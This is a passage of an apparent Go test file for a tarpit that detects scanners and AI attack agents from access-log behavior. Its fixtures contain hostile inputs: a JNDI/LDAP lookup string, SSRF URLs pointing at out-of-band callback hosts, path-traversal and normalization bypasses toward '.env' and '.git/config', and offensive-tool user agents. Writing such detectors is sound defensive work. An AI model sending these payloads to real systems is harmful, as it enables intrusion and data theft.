package tarpit

import (
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

const (
	testBrowserUA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"
	testFieldSrc  = "198.51.100.40"
)

var testFieldBase = time.Date(2026, 5, 4, 9, 0, 0, 0, time.UTC)

// fieldReq is one access-log line: at is seconds from testFieldBase, cut to whole seconds as in CLF logs.
type fieldReq struct {
	at     float64
	method string
	target string // path and query as received
	status int
	ua     string
	header http.Header
	body   string
}

func (r fieldReq) observation(src string) ProbeObservation {
	path, _, _ := strings.Cut(r.target, "?")
	ua := r.ua
	if ua == "" {
		ua = testBrowserUA
	}
	return ProbeObservation{
		SourceIP:   src,
		Timestamp:  testFieldBase.Add(time.Duration(r.at) * time.Second),
		Method:     r.method,
		Path:       path,
		UserAgent:  ua,
		StatusCode: r.status,
		Markers:    InspectRequest(RequestInspection{RawTarget: r.target, Header: r.header, Body: r.body}),
	}
}

// observeAll replays reqs from one source through an access-log detector and returns every assessment.
func observeAll(reqs []fieldReq) []DetectionAssessment {
	det := NewCadenceDetector(DetectorConfig{ProductionAccessLogMode: true})
	out := make([]DetectionAssessment, 0, len(reqs))
	for _, r := range reqs {
		out = append(out, det.Observe(r.observation(testFieldSrc)))
	}
	return out
}

func lastAssessment(reqs []fieldReq) DetectionAssessment {
	all := observeAll(reqs)
	return all[len(all)-1]
}

func get(at float64, target string, status int) fieldReq {
	return fieldReq{at: at, method: http.MethodGet, target: target, status: status}
}

func post(at float64, target string, status int) fieldReq {
	return fieldReq{at: at, method: http.MethodPost, target: target, status: status}
}

func requireSignal(t *testing.T, a DetectionAssessment, signal string) {
	t.Helper()
	if !hasSignal(a, signal) {
		t.Fatalf("expected %s, got %+v", signal, a)
	}
}

func requireNoSignal(t *testing.T, a DetectionAssessment, signal string) {
	t.Helper()
	if hasSignal(a, signal) {
		t.Fatalf("unexpected %s: %+v", signal, a)
	}
}

func TestFieldReportUserAgents(t *testing.T) {
	for _, ua := range []string{
		"ReconProbe/1.0", "artex-pentest/1.0", "artex-readonly/1.0",
		"HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)", "HexStrike-BrowserAgent/1.0 (Security Testing)", "HexStrike/7.0",
		"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)", "CyberStrikeAI", "cyberstrike/2.4.1",
	} {
		if p := profileUserAgent(ua); !p.artex || p.scanner {
			t.Errorf("%q: want framework product, got %+v", ua, p)
		}
	}
	for _, ua := range []string{"vllm-scanner/0.1.0", "oh-llama/1.0", "OllamaNoKeyCheck/1.0", "ApiHunt/1.0", "llamascan"} {
		if p := profileUserAgent(ua); !p.scanner || p.artex {
			t.Errorf("%q: want scanner product, got %+v", ua, p)
		}
	}
	for _, ua := range []string{
		"reconprober/1.0", "my-azure-toolkit-ui/3", "CyberStrike Esports App", "apihunter/2", "Azure Toolkit for IntelliJ, v3.90",
	} {
		if p := profileUserAgent(ua); p != (userAgentProfile{}) {
			t.Errorf("%q: unexpected markers %+v", ua, p)
		}
	}

	// The two generic names weigh as a generic client alone, and as framework or scanner next to offensive behavior.
	for ua, signal := range map[string]string{"azure-toolkit/1.0": "artex_framework_ua", "scanner-go/1": "known_scanner_signature"} {
		alone := observeAll([]fieldReq{{method: "GET", target: "/api/items", status: 200, ua: ua}})[0]
		if alone.Label != LabelBackgroundProbe || alone.ScannerScore != 5 || hasSignal(alone, signal) || !hasSignal(alone, "generic_http_client_ua") {
			t.Errorf("%s alone: %+v", ua, alone)
		}
		with := observeAll([]fieldReq{
			{method: "GET", target: "/zz-notexist-81", status: 404, ua: ua},
			{at: 2, method: "GET", target: "/zznotexist-82", status: 404, ua: ua},
		})
		if !hasSignal(with[0], signal) || with[0].Label != LabelBackgroundProbe || with[1].Label != LabelAutomatedScanner {
			t.Errorf("%s with calibration requests: %+v", ua, with)
		}
	}
}

func TestOffensiveToolHeader(t *testing.T) {
	const secret = "value-that-must-not-be-kept"
	for name, want := range map[string]string{
		"X-ARTX-KEY": "X-ARTX-KEY", "X-Implant-Token": "X-Implant-Token", "X-CyberStrike-Session": "X-CyberStrike-*",
		"X-Cairn-Worker": "X-Cairn-Worker",
	} {
		h := http.Header{}
		h.Set(name, secret)
		m := InspectRequest(RequestInspection{RawTarget: "/", Header: h})
		if m.OffensiveHeader != want {
			t.Errorf("%s: got %q", name, m.OffensiveHeader)
		}
		if strings.Contains(fmt.Sprintf("%+v", m), secret) {
			t.Errorf("%s: header value kept in markers", name)
		}
		a := observeAll([]fieldReq{{method: "GET", target: "/", status: 200, header: h}})[0]
		requireSignal(t, a, signalOffensiveToolHeader)
		if a.Label != LabelAutomatedScanner || a.OffensiveHeader != want {
			t.Errorf("%s: %+v", name, a)
		}
	}
	unset := InspectRequest(RequestInspection{RawTarget: "/", Header: http.Header{"X-Artx-Key": {"-"}}})
	if unset.OffensiveHeader != "" {
		t.Errorf("unset access-log field counted as a header")
	}

	session := http.Header{"X-Session-Token": {secret}}
	alone := observeAll([]fieldReq{{method: "GET", target: "/api/me", status: 200, header: session}})[0]
	if hasSignal(alone, signalOffensiveToolHeader) || alone.ScannerScore != 0 || alone.AgentScore != 0 {
		t.Errorf("X-Session-Token alone: %+v", alone)
	}
	named := observeAll([]fieldReq{{method: "GET", target: "/api/me", status: 200, header: session, ua: "CyberStrikeAI/1.0"}})[0]
	if hasSignal(named, signalOffensiveToolHeader) {
		t.Errorf("X-Session-Token of an app with the name of a framework: %+v", named)
	}
	with := observeAll([]fieldReq{{method: "GET", target: "/.env", status: 404, header: session, ua: "CyberStrikeAI/1.0"}})[0]
	requireSignal(t, with, signalOffensiveToolHeader)
}

func TestStrixFixedUserAgentOnlyAddsWeight(t *testing.T) {
	var browsing []fieldReq
	for i := 0; i < 20; i++ {
		r := get(float64(i*9), fmt.Sprintf("/catalog/section-%d", i), 200)
		r.ua = strixFixedUserAgent
		browsing = append(browsing, r)
	}
	a := lastAssessment(browsing)
	if a.AgentScore != 0 || a.ScannerScore != 0 || a.Label != LabelBackgroundProbe {
		t.Fatalf("a Chrome 131 user on Linux must not score: %+v", a)
	}
	requireSignal(t, a, signalStrixFixedUA)

	plain := get(200, "/zzz-nonexistent-xyz123", 404)
	strix := plain
	strix.ua = strixFixedUserAgent
	if p, s := lastAssessment([]fieldReq{plain}), lastAssessment([]fieldReq{strix}); s.AgentScore != p.AgentScore+15 || s.ScannerScore != p.ScannerScore+10 {
		t.Fatalf("expected added weight next to offensive behavior: %+v vs %+v", s, p)
	}
	newer := strings.Replace(strixFixedUserAgent, "131", "143", 1)
	if profileUserAgent(newer).strixFixed {
		t.Fatalf("only the exact string matches")
	}
}

func TestNonexistentPathProbe(t *testing.T) {
	shapes := map[string]uint8{
		"/zzz-nonexistent-xyz123":            markerStrong,
		"/Notexist-xyz":                      markerStrong,
		"/zz-notexist-abc":                   markerStrong,
		"/zznotexist-7f3a":                   markerStrong,
		"/artx-nonexistent":                  markerStrong,
		"/artx-nonexistent99.php":            markerStrong,
		"/api/v1/zz-notexist-1":              markerStrong,
		"/does-not-exist":                    markerStrong,
		"/nonexistent-page":                  markerStrong,
		"/zzq":                               markerWeak,
		"/zzz123":                            markerWeak,
		"/blog/nonexistent-variable-error":   markerNone,
		"/questions/file-does-not-exist-fix": markerNone,
		"/existing-customers":                markerNone,
		"/zzz/characters":                    markerNone, // game abbreviation
		"/artists/zz-top":                    markerNone,
		"/artists/zztop":                     markerNone,
		"/pizza":                             markerNone,
	}
	for path, want := range shapes {
		m := InspectRequest(RequestInspection{RawTarget: path})
		if got := calibrationShape(pathSegments(m.CanonicalPath)); got != want {
			t.Errorf("calibrationShape(%q) = %d, want %d", path, got, want)
		}
	}

	for _, tc := range []struct {
		target string
		status int
		want   bool
	}{
		{"/zz-notexist-1", 404, true},
		{"/zz-notexist-1", 403, true},
		{"/zz-notexist-1", 200, true}, // soft 200
		{"/zz-notexist-1", 301, false},
		{"/zz-notexist-1", 502, false},
		{"/zzq", 404, true},
		{"/zzq", 200, false}, // a working short link
	} {
		a := lastAssessment([]fieldReq{get(0, tc.target, tc.status)})
		if hasSignal(a, signalNonexistentPathProbe) != tc.want {
			t.Errorf("%s %d: got %+v", tc.target, tc.status, a)
		}
		if a.Label != LabelBackgroundProbe {
			t.Errorf("%s %d: one baseline request must not raise a label: %+v", tc.target, tc.status, a)
		}
	}

	followed := []fieldReq{get(0, "/zzz-nonexistent-xyz123", 404)}
	for i, p := range []string{"/backup", "/old", "/staging", "/console", "/debug"} {
		followed = append(followed, get(float64(10+i*70), p, 404)) // outside the short burst window
	}
	a := lastAssessment(followed)
	requireSignal(t, a, signalNonexistentPathProbe)
	if a.Label != LabelExperimentalAgentSuspected {
		t.Fatalf("baseline followed by guesses: %+v", a)
	}

	// On a decoy listener the status is recorded after classification.
	det := NewCadenceDetector(DetectorConfig{})
	r := get(0, "/zz-notexist-4", 0)
	requireSignal(t, det.Observe(r.observation(testFieldSrc)), signalNonexistentPathProbe)
}

func TestForbiddenRoutesCountAsEnumeration(t *testing.T) {
	var sweep []fieldReq
	for i := 0; i < 14; i++ {
		sweep = append(sweep, get(float64(i*40), fmt.Sprintf("/internal-area-%c", 'a'+i), 403))
	}
	requireSignal(t, lastAssessment(sweep), "low_and_slow_enum")

	// A signed-in user with a limited role: many pages open, some are forbidden.
	var user []fieldReq
	for i := 0; i < 60; i++ {
		status := 200
		if i%4 == 3 {
			status = 403
		}
		user = append(user, get(float64(i*25), fmt.Sprintf("/workspace/area-%c%c", 'a'+i/10, 'a'+i%10), status))
	}
	for i, a := range observeAll(user) {
		if a.Label != LabelBackgroundProbe || len(a.Signals) != 0 {
			t.Fatalf("request %d of a signed-in user flagged: %+v", i, a)
		}
	}
}

func TestForbiddenDiffFuzz(t *testing.T) {
	var ids, named []fieldReq
	for i := 0; i < 14; i++ {
		status := 403
		if i%4 == 0 {
			status = 200
		}
		ids = append(ids, get(float64(i)*1.4, fmt.Sprintf("/api/orders/%d/invoice", 100+i), status))
		named = append(named, get(float64(i)*1.4, fmt.Sprintf("/files/report%c.pdf.bak", 'a'+i), status))
	}
	for name, reqs := range map[string][]fieldReq{"ids": ids, "names": named} {
		a := lastAssessment(reqs)
		if !hasSignal(a, signalForbiddenDiffFuzz) || a.Label == LabelBackgroundProbe {
			t.Errorf("%s: %+v", name, a)
		}
	}

	// A dashboard of a limited role: every page load asks the same API resources, a third is forbidden.
	var dashboard []fieldReq
	for load := 0; load < 6; load++ {
		for i := 0; i < 18; i++ {
			status := 200
			if i%3 == 0 {
				status = 403
			}
			dashboard = append(dashboard, get(float64(load*40+i/9), fmt.Sprintf("/api/v1/resource-%c", 'a'+i), status))
		}
	}
	// One page load fetches the details of a list of items with mixed permissions.
	var list []fieldReq
	for i := 0; i < 20; i++ {
		status := 200
		if i%2 == 0 {
			status = 403
		}
		list = append(list, get(float64(i/10), fmt.Sprintf("/api/files/%d", 500+i), status))
	}
	// The same page reloaded for minutes, with most of its resources forbidden.
	var reloaded []fieldReq
	for load := 0; load < 6; load++ {
		for i := 0; i < 12; i++ {
			status := 403
			if i%3 == 0 {
				status = 200
			}
			reloaded = append(reloaded, get(float64(load*40+i/6), fmt.Sprintf("/api/v1/resource-%c", 'a'+i), status))
		}
	}
	for name, reqs := range map[string][]fieldReq{"dashboard": dashboard, "list": list, "reloaded page": reloaded} {
		for i, a := range observeAll(reqs) {
			if hasSignal(a, signalForbiddenDiffFuzz) {
				t.Errorf("%s, request %d: %+v", name, i, a)
				break
			}
		}
	}
}

func TestAuthPathVariantSweep(t *testing.T) {
	variants := []string{
		"/sso/login", "/saml/login", "/saml2/sso", "/adfs/ls/idpinitiatedsignon", "/oauth2/authorize", "/oidc/auth",
		"/auth/sso", "/sso/saml", "/api/sso/login", "//sso//login/", "/sso/./login", "/login.do", "/user/sign-in", "/idp/login",
	}
	var reqs []fieldReq
	for i, v := range variants {
		reqs = append(reqs, post(float64(i*2), v, 404))
	}
	all := observeAll(reqs)
	for i, a := range all {
		if got, want := hasSignal(a, signalAuthPathVariantSweep), i+1 >= authVariantMinRejected; got != want {
			t.Fatalf("after %d spellings: signal=%v %+v", i+1, got, a)
		}
	}
	if last := all[len(all)-1]; last.Label != LabelExperimentalAgentSuspected {
		t.Fatalf("got %+v", last)
	}

	// A site that answers 200 to every path.
	reqs = nil
	for i := 0; i < authVariantMinTotal; i++ {
		reqs = append(reqs, get(float64(i*3), fmt.Sprintf("/sso%d/login", i), 200))
	}
	requireSignal(t, lastAssessment(reqs), signalAuthPathVariantSweep)

	// An identity console mounted under /auth: normal work, then every resource answers 401.
	var console []fieldReq
	for i := 0; i < 30; i++ {
		status := 200
		if i >= 20 {
			status = 401
		}
		console = append(console, get(float64(i*8), fmt.Sprintf("/auth/admin/realms/main/view-%c%c", 'a'+i/10, 'a'+i%10), status))
	}
	for i, a := range observeAll(console) {
		if hasSignal(a, signalAuthPathVariantSweep) {
			t.Fatalf("request %d of an identity console flagged: %+v", i, a)
		}
	}

	// A complete browser sign-in with an auth library, then an expired session.
	flow := []fieldReq{
		get(0, "/login", 200), get(1, "/api/auth/providers", 200), get(1, "/api/auth/csrf", 200), get(1, "/api/auth/session", 200),
		post(6, "/api/auth/signin/example", 302), get(9, "/api/auth/callback/example?code=4f0a9b7c21d84e55aa10&state=Zm9vYmFyYmF6", 302),
		get(10, "/api/auth/session", 200), post(60, "/api/auth/signout", 200), get(61, "/login", 200),
		get(120, "/api/auth/session", 401), get(120, "/api/auth/refresh", 401), get(121, "/api/auth/me", 401),
	}
	for i := 0; i < 20; i++ { // reading the documentation about SSO
		flow = append(flow, get(float64(130+i*6), fmt.Sprintf("/docs/sso/provider-%c", 'a'+i), 200))
	}
	for i, a := range observeAll(flow) {
		if hasSignal(a, signalAuthPathVariantSweep) {
			t.Fatalf("request %d of a sign-in flow flagged: %+v", i, a)
		}
	}
}

func TestAccountRecoveryAbuse(t *testing.T) {
	repeat := func(n int, gap float64, method, target string, status int) []fieldReq {
		var out []fieldReq
		for i := 0; i < n; i++ {
			out = append(out, fieldReq{at: float64(i) * gap, method: method, target: strings.ReplaceAll(target, "#", fmt.Sprintf("%06d", 4711+i)), status: status})
		}
		return out
	}
	positive := map[string][]fieldReq{
		"forgot password submissions": repeat(8, 5, "POST", "/api/auth/forgot-password", 200),
		"registrations":               repeat(10, 5, "POST", "/register", 422),
		"tokens in the query":         repeat(5, 5, "GET", "/reset-password?token=#", 400),
		"tokens in the path":          repeat(5, 5, "GET", "/password/reset/#", 404),
		"rate-limited submissions":    append(repeat(4, 5, "POST", "/forgot-password", 200), repeat(24, 5, "POST", "/forgot-password", 429)...),
	}
	for name, reqs := range positive {
		a := lastAssessment(reqs)
		if !hasSignal(a, signalAccountRecoveryAbuse) || a.Label == LabelBackgroundProbe {
			t.Errorf("%s: %+v", name, a)
		}
	}
	negative := map[string][]fieldReq{
		"mail did not arrive":            repeat(4, 60, "POST", "/forgot-password", 200),
		"form validation errors":         repeat(6, 15, "POST", "/register", 422),
		"mobile client retrying":         repeat(12, 6, "POST", "/api/auth/register", 503),
		"push token registration":        repeat(30, 6, "POST", "/api/push/register", 201),
		"device registration":            repeat(30, 6, "POST", "/api/devices/register", 201),
		"mail gateway opens reset links": repeat(20, 6, "GET", "/reset-password?token=#", 200),
		"cache reset job":                repeat(30, 20, "POST", "/ops/cache/reset", 200),
	}
	for name, reqs := range negative {
		if a := lastAssessment(reqs); hasSignal(a, signalAccountRecoveryAbuse) {
			t.Errorf("%s: %+v", name, a)
		}
	}

	// Tokens in a request body are seen only on the live path.
	var body []fieldReq
	for i := 0; i < 5; i++ {
		body = append(body, fieldReq{at: float64(i), method: "POST", target: "/api/reset-password", status: 400, body: fmt.Sprintf(`{"token":"%06d","password":"x"}`, i)})
	}
	requireSignal(t, lastAssessment(body), signalAccountRecoveryAbuse)

	for in, want := range map[string]string{
		"/reset-password/AbC123def":   "/reset-password/",
		"/password/reset/MQ/c1-4e5f":  "/password/reset/",
		"/users/password/reset":       "/users/password/reset",
		"/api/orders/reset-9981":      "/api/orders/reset-9981",
		"/forgot-password":            "/forgot-password",
		"/api/v1/things/AbC123defGHI": "/api/v1/things/AbC123defGHI",
	} {
		if got := RedactRecoveryToken(in); got != want {
			t.Errorf("RedactRecoveryToken(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestForgedOAuthCallback(t *testing.T) {
	cases := map[string]uint8{
		"/callback?code=AAAA&state=notvalidb64!!":                            markerStrong,
		"/auth/callback?state=notvalidb64%21%21&code=xxxxxxxx":               markerStrong,
		"/oauth/callback?code=fake_code&state=%zz":                           markerStrong,
		"/callback?code=AAAA":                                                markerWeak,
		"/api/auth/callback/x?code=test&state=Zm9vYmFyYmF6":                  markerWeak,
		"/callback?code=ab1&state=bad^^":                                     markerWeak,
		"/callback?code=4%2F0AfJohXl9cQ2b7&state=eyJhIjoxfQ%3D%3D":           markerNone,
		"/callback?code=9f2c61b0a7d84e55aa10&state=%7B%22to%22%3A%22/%22%7D": markerNone,
		"/callback?code=9f2c61b0a7d84e55aa10&state=https://app.example.com/": markerNone,
		"/callback?error=access_denied&state=abc":                            markerNone,
		"/callback?code=undefined&state=undefined":                           markerNone,
		"/payments/callback?code=0000&order=17":                              markerNone,
		"/search?code=AAAA&state=notvalidb64!!":                              markerNone,
	}
	for target, want := range cases {
		m := InspectRequest(RequestInspection{RawTarget: target})
		if m.forgedOAuth != want {
			t.Errorf("%s: got %d, want %d", target, m.forgedOAuth, want)
		}
		if strings.Contains(fmt.Sprintf("%+v", m), "notvalid") {
			t.Errorf("%s: state value kept in markers", target)
		}
	}
	strong := lastAssessment([]fieldReq{get(0, "/callback?code=AAAA&state=notvalidb64!!", 400)})
	requireSignal(t, strong, signalForgedOAuthCallback)
	if strong.Label != LabelAutomatedScanner {
		t.Errorf("got %+v", strong)
	}
	if weak := lastAssessment([]fieldReq{get(0, "/callback?code=test", 400)}); weak.Label != LabelBackgroundProbe {
		t.Errorf("one placeholder code must not raise a label: %+v", weak)
	}
}

func TestPathNormalizationProbe(t *testing.T) {
	for raw, want := range map[string]struct {
		canonical string
		trick     uint8
	}{
		"//front-door//back-room/":       {"/front-door/back-room", markerWeak},
		"/admin/./users":                 {"/admin/users", markerStrong},
		"/public/..;/admin":              {"/admin", markerStrong},
		"/admin%2fusers":                 {"/admin/users", markerStrong},
		"/%61dmin/%2e/users":             {"/admin/users", markerStrong},
		"/admin%252fusers":               {"/admin/users", markerStrong},
		"/ADMIN/users/.":                 {"/admin/users", markerStrong},
		"/app/home;jsessionid=0F1E2D":    {"/app/home", markerNone},
		"/proxy/https://example.com/a.b": {"/proxy/https:/example.com/a.b", markerNone},
		"/plain/path":                    {"/plain/path", markerNone},
	} {
		if m := InspectRequest(RequestInspection{RawTarget: raw}); m.CanonicalPath != want.canonical || m.pathTrick != want.trick {
			t.Errorf("%q: %q %d, want %+v", raw, m.CanonicalPath, m.pathTrick, want)
		}
	}
	if m := InspectRequest(RequestInspection{RawTarget: "http://app.example.com/admin?x=1"}); m.CanonicalPath != "/admin" || m.pathTrick != markerNone {
		t.Errorf("absolute-form target: %+v", m)
	}
	for raw, want := range map[string]string{
		"/a%5cb/../.env": "/.env", "/a\\..\\.env": "/a\\..\\.env", "/" + strings.Repeat("x", 100<<10) + "/../.env": "/.env", "/.git/config;x": "/.git/config",
	} {
		if m := InspectRequest(RequestInspection{RawTarget: raw}); m.FilePath() != want {
			t.Errorf("%.40q is the file %q, want %q", raw, m.FilePath(), want)
		}
	}

	refused := get(0, "/admin/users", 403)
	for _, variant := range []string{"/admin/..;/admin/users", "/admin/./users", "/admin%2fusers", "/admin/%2e/users", "/admin%252fusers"} {
		a := lastAssessment([]fieldReq{refused, get(3, variant, 403)})
		if !hasSignal(a, signalPathNormalization) || a.Label != LabelAutomatedScanner {
			t.Errorf("%s after a refusal: %+v", variant, a)
		}
		if a := lastAssessment([]fieldReq{get(3, variant, 403)}); hasSignal(a, signalPathNormalization) {
			t.Errorf("%s without a refused plain spelling: %+v", variant, a)
		}
	}
	requireSignal(t, lastAssessment([]fieldReq{refused, get(2, "//admin/users", 403), get(4, "/admin//users", 403)}), signalPathNormalization)

	// A client that joins a base URL and a path with two slashes, before and after sign-in.
	requireNoSignal(t, lastAssessment([]fieldReq{get(0, "/api/me", 401), get(1, "//api/me", 401), get(9, "//api/me", 200)}), signalPathNormalization)
	// Encoded slashes inside an identifier.
	requireNoSignal(t, lastAssessment([]fieldReq{get(0, "/api/v4/projects/team%2fapp", 401), get(5, "/api/v4/projects/team%2fapp", 200)}), signalPathNormalization)
}

func TestIsSignInRoute(t *testing.T) {
	for path, want := range map[string]bool{
		"/login": true, "/wp-login.php": true, "/api/v1/auths/signin": true, "/api/auth": true, "/auth/local": true, "/session": true,
		"/api/auth/callback/credentials": true, "/auth/realms/main/login-actions/authenticate": true, "/admin/auth/mfa": true,
		"/auth/graphql": false, "/auth/users": false, "/auth/admin/realms/main/clients/web": false, "/oauth/token": false,
		"/api/auth/refresh": false, "/auth/logout": false, "/api/auth/register": false, "/api/orders": false, "/": false,
	} {
		if got := isSignInRoute(pathSegments(path)); got != want {
			t.Errorf("isSignInRoute(%q) = %v", path, got)
		}
	}
}

func failedSignIns(n int, gap float64, target string) []fieldReq {
	var out []fieldReq
	for i := 0; i < n; i++ {
		out = append(out, post(float64(i)*gap, target, 401))
	}
	return out
}

func TestAuthSuccessAfterFailures(t *testing.T) {
	positive := map[string][]fieldReq{
		"fast run then redirect":  append(failedSignIns(10, 1, "/login"), post(12, "/login", 302)),
		"unlisted sign-in route":  append(failedSignIns(12, 1, "/portal/user/sign-in"), post(14, "/portal/user/sign-in", 200)),
		"slow run":                append(failedSignIns(30, 40, "/api/login"), post(1300, "/api/login", 200)),
		"protected route opens":   append(append([]fieldReq{get(0, "/admin/users", 403)}, failedSignIns(12, 1, "/login")...), get(15, "/admin/users", 200)),
		"interrupted by a signin": append(append(append(failedSignIns(16, 2, "/login"), post(33, "/login", 200)), failedSignIns(16, 2, "/login")...), post(70, "/login", 200)),
	}
	for name, reqs := range positive {
		a := lastAssessment(reqs)
		if !hasSignal(a, signalAuthSuccessAfterFails) || a.Label != LabelExperimentalAgentSuspected {
			t.Errorf("%s: %+v", name, a)
		}
		before := observeAll(reqs)[len(reqs)-2]
		if name != "interrupted by a signin" && hasSignal(before, signalAuthSuccessAfterFails) {
			t.Errorf("%s: raised before the success: %+v", name, before)
		}
	}

	var backoff []fieldReq // stored password no longer valid, exponential backoff capped at a minute
	at := 0.0
	for i, gap := 0, 1.0; i < 14; i++ {
		backoff = append(backoff, post(at, "/api/login", 401))
		at += gap
		gap = min(gap*2, 60)
	}
	backoff = append(backoff, post(at, "/api/login", 200))

	var office []fieldReq // many people behind one address
	for i := 0; i < 60; i++ {
		status := 200
		if i%3 == 0 {
			status = 401
		}
		office = append(office, post(float64(i*7), "/login", status))
	}
	var refresh []fieldReq // expired refresh token, then a normal sign-in
	for i := 0; i < 60; i++ {
		refresh = append(refresh, post(float64(i*5), "/oauth/token", 401))
	}
	refresh = append(refresh, post(310, "/oauth/token", 200))
	var polling []fieldReq // session expires while a page polls
	for i := 0; i < 60; i++ {
		polling = append(polling, get(float64(i), "/api/notifications", 401))
	}
	polling = append(polling, post(62, "/login", 401), post(70, "/login", 200), get(71, "/api/notifications", 200))

	negative := map[string][]fieldReq{
		"two typing mistakes":    append(failedSignIns(2, 9, "/login"), post(30, "/login", 302), get(31, "/account", 200)),
		"nine typing mistakes":   append(failedSignIns(9, 9, "/login"), post(90, "/login", 302)),
		"login page after a run": append(failedSignIns(12, 1, "/login"), get(20, "/login", 200)),
		"stored password":        backoff,
		"office address":         office,
		"refresh token":          refresh,
		"polling":                polling,
	}
	for name, reqs := range negative {
		for i, a := range observeAll(reqs) {
			if hasSignal(a, signalAuthSuccessAfterFails) {
				t.Errorf("%s, request %d: %+v", name, i, a)
				break
			}
		}
	}

	// Live path: the status is known after classification, so the next request carries the signal.
	det := NewCadenceDetector(DetectorConfig{})
	live := func(at float64, method, target string, status int) DetectionAssessment {
		a := det.Observe(fieldReq{at: at, method: method, target: target}.observation(testFieldSrc))
		det.RecordResponseStatus(testFieldSrc, status)
		return a
	}
	for i := 0; i < 11; i++ {
		live(float64(i), "POST", "/login", 401)
	}
	requireNoSignal(t, live(12, "POST", "/login", 302), signalAuthSuccessAfterFails)
	requireSignal(t, live(13, "GET", "/account", 200), signalAuthSuccessAfterFails)
}

func TestMachineCadence(t *testing.T) {
	var agent []fieldReq
	for i := 0; i < 18; i++ { // reported burst: median 1.4 s over about 25 s
		method := http.MethodGet
		if i%5 == 4 {
			method = http.MethodPost
		}
		agent = append(agent, fieldReq{at: float64(i) * 1.4, method: method, target: fmt.Sprintf("/section-%c/step-%c", 'a'+i%6, 'a'+i), status: 200})
	}
	a := lastAssessment(agent)
	if !hasSignal(a, signalMachineCadence) || a.AgentScore != 10 || a.ScannerScore != 5 || a.Label != LabelBackgroundProbe {
		t.Fatalf("cadence must add score and nothing else: %+v", a)
	}

	var pages []fieldReq // page load of one document, assets and API calls over two seconds, then reading
	for p := 0; p < 12; p++ {
		at := float64(p * 14)
		pages = append(pages, get(at, fmt.Sprintf("/shop/page-%c", 'a'+p), 200))
		for i := 0; i < 8; i++ {
			pages = append(pages, get(at+float64(i/4), fmt.Sprintf("/static/chunk-%d-%d.js", p, i), 200))
		}
		for i := 0; i < 5; i++ {
			pages = append(pages, get(at+1+float64(i/3), fmt.Sprintf("/api/widget-%c/data-%c", 'a'+i, 'a'+p), 200))
		}
	}
	var spa []fieldReq // two endpoints polled every second while the user clicks every four seconds
	for i := 0; i < 120; i++ {
		spa = append(spa, get(float64(i), "/api/notifications", 200), get(float64(i), "/api/presence", 200))
		if i%4 == 0 {
			spa = append(spa, get(float64(i), fmt.Sprintf("/api/view-%c/%d", 'a'+i%20, i), 200))
		}
	}
	var tiles, video []fieldReq
	for i := 0; i < 60; i++ {
		tiles = append(tiles, get(float64(i), fmt.Sprintf("/tiles/12/%d/%d", 650+i, 1500+i), 200))
		video = append(video, get(float64(i*2), fmt.Sprintf("/media/seg-%d.m4s", i), 206))
	}
	for name, reqs := range map[string][]fieldReq{"page loads": pages, "polling page": spa, "map tiles": tiles, "video": video} {
		for i, a := range observeAll(reqs) {
			if hasSignal(a, signalMachineCadence) {
				t.Errorf("%s, request %d: %+v", name, i, a)
				break
			}
		}
	}
}

func TestOOBCallbackInRequest(t *testing.T) {
	positive := []struct {
		name, service string
		in            RequestInspection
	}{
		{"query", "Interactsh", RequestInspection{RawTarget: "/fetch?url=http://c9k2.oast.fun/x"}},
		{"query, encoded once", "Interactsh", RequestInspection{RawTarget: "/fetch?url=http%3A%2F%2Fc9k2%2Eoast%2Epro"}},
		{"query, encoded twice", "webhook.site", RequestInspection{RawTarget: "/fetch?url=https%253A%252F%252Fwebhook%252Esite%252F1b2c"}},
		{"JSON body", "Burp Collaborator", RequestInspection{RawTarget: "/api/import", Body: `{"src":"https:\/\/ab12.OASTIFY.com/a"}`}},
		{"header", "Interactsh", RequestInspection{RawTarget: "/", Header: http.Header{"X-Api-Version": {"${jndi:ldap://q1.interact.sh/a}"}}}},
		{"referer with an OAST domain", "Interactsh", RequestInspection{RawTarget: "/", Header: http.Header{"Referer": {"http://q1.oast.live/"}}}},
		{"host header", "Interactsh", RequestInspection{RawTarget: "/", Host: "q1.oast.site"}},
		{"request bin", "RequestBin.net", RequestInspection{RawTarget: "/hook?u=requestbin.net/r/abc"}},
		{"blind injection service wins", "CEYE", RequestInspection{RawTarget: "/x?a=https://webhook.site/1&b=q.ceye.io"}},
	}
	for _, tc := range positive {
		m := InspectRequest(tc.in)
		if m.OOBService != tc.service {
			t.Errorf("%s: got %q, want %q", tc.name, m.OOBService, tc.service)
		}
		if s := fmt.Sprintf("%+v", m); strings.Contains(s, "c9k2") || strings.Contains(s, "ab12") || strings.Contains(s, "1b2c") {
			t.Errorf("%s: request value kept in markers: %s", tc.name, s)
		}
	}
	for name, in := range map[string]RequestInspection{
		"visit from a request bin": {RawTarget: "/", Header: http.Header{"Referer": {"https://webhook.site/"}}},
		"site behind a tunnel":     {RawTarget: "/", Host: "calm-river.trycloudflare.com", Header: http.Header{"Origin": {"https://calm-river.trycloudflare.com"}, "X-Forwarded-Host": {"calm-river.trycloudflare.com"}}},
		"similar names":            {RawTarget: "/q?a=mywebhook.site&b=oast.fun.example.com&c=toast.funny.example&d=webhook.site.example.org"},
		"vendor production root":   {RawTarget: "/q?u=https://api.ngrok.com/x"},
	} {
		if m := InspectRequest(in); m.OOBService != "" {
			t.Errorf("%s: matched %q", name, m.OOBService)
		}
	}

	oast := lastAssessment([]fieldReq{get(0, "/fetch?url=http://c9k2.oast.fun/x", 200)})
	if !hasSignal(oast, signalOOBCallbackInRequest) || oast.Label != LabelAutomatedScanner || oast.OOBService != "Interactsh" {
		t.Errorf("OAST domain: %+v", oast)
	}
	// A developer enters a request bin as webhook target of the application.
	bin := lastAssessment([]fieldReq{get(0, "/settings/webhooks/test?target=https://webhook.site/1b2c", 200)})
	if !hasSignal(bin, signalOOBCallbackInRequest) || bin.Label != LabelBackgroundProbe {
		t.Errorf("request bin: %+v", bin)
	}
}

func TestClientBundleReconChain(t *testing.T) {
	chain := []fieldReq{
		get(0, "/", 200), get(2, "/assets/index-4f1c.js", 200), get(4, "/assets/index-4f1c.js.map", 200),
		get(6, "/api/account/settings", 401), get(8, "/api/admin/users", 403), get(10, "/api/billing/plans", 200),
	}
	a := lastAssessment(chain)
